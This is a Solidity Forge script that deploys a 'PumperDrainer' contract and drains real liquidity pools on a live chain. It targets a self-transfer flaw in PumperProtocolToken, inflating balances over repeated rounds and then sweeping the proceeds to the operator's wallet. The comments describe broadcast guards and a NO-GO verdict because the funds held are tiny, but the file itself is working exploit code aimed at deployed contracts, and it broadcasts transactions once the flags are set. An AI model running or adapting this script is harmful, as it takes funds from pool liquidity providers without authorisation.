// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import {PumperDrainer} from "../src/PumperDrainer.sol";
import {PumperTargets} from "../src/PumperTargets.sol";

interface IERC20V {
    function balanceOf(address) external view returns (uint256);
    function symbol() external view returns (string memory);
}

/// @notice Guarded Forge script for the PumperProtocolToken self-transfer pool drain.
///         Default invocation (run.sh / submit.sh --dry-run) simulates only.
///         Live broadcast requires --broadcast + CONFIRM_BROADCAST=YES + PRIVATE_RPC_URL.
///         Verdict for EX-96 is NO-GO (economics < $5); do not broadcast on mainnet.
contract PumperDrainScript is Script {
    address constant WETH = 0x817997Ca8394E26CCE3dE3A076a4889b27DbF9dE; // WgUSDT, 18 decimals, wrapped native USDT0/gUSDT

    function run() external {
        require(block.chainid == 988, "wrong chain: need Stable 988");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);
        require(owner.code.length == 0, "owner must be EOA");
        bool simFund = vm.envOr("SIMULATE_FUND", false);
        if (simFund) { vm.deal(owner, 3 ether); console2.log("SIMULATE_FUND=1 (fork-only balance deal; not for live broadcast)"); }

        uint256 limit = vm.envOr("TARGET_LIMIT", uint256(3));
        uint256 buyValue = vm.envOr("BUY_VALUE_WEI", uint256(1e13));
        uint256 rounds = vm.envOr("INFLATE_ROUNDS", uint256(34));

        (address[] memory tokens, address[] memory lps, address[] memory pools) = PumperTargets.getPoolTargets();
        uint256 n = PumperTargets.poolCount();
        if (limit > n) limit = n;

        uint256 sum = 0;
        for (uint256 i; i < n; i++) {
            sum += IERC20V(WETH).balanceOf(pools[i]) + IERC20V(WETH).balanceOf(tokens[i]);
        }
        console2.log("chainId", block.chainid);
        console2.log("owner", owner);
        console2.log("targets_in_evidence", n);
        console2.log("this_run_limit", limit);
        console2.log("live_WgUSDT_total_all_targets_wei", sum);
        console2.log("NOTE: NO-GO; total custody < $5 and outbound LayerZero quote ~1.59 USDT0");

        vm.startBroadcast(pk);
        PumperDrainer drainer = new PumperDrainer();
        for (uint256 i; i < limit; i++) {
            uint256 beforeBal = IERC20V(WETH).balanceOf(pools[i]);
            drainer.drainPool{value: buyValue}(lps[i], tokens[i], buyValue, rounds);
            uint256 afterBal = IERC20V(WETH).balanceOf(pools[i]);
            console2.log("drained_pool", pools[i]);
            console2.log("pool_WgUSDT_before", beforeBal);
            console2.log("pool_WgUSDT_after", afterBal);
        }
        drainer.sweep(payable(owner));
        vm.stopBroadcast();
    }
}
